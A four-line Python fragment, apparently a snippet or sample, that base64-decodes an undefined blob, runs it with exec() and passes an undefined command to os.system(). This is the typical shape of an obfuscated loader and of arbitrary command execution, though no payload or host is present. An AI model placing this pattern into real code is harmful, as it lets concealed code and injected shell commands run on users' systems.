import os, base64
code = base64.b64decode(blob)
exec(code)
os.system(cmd)
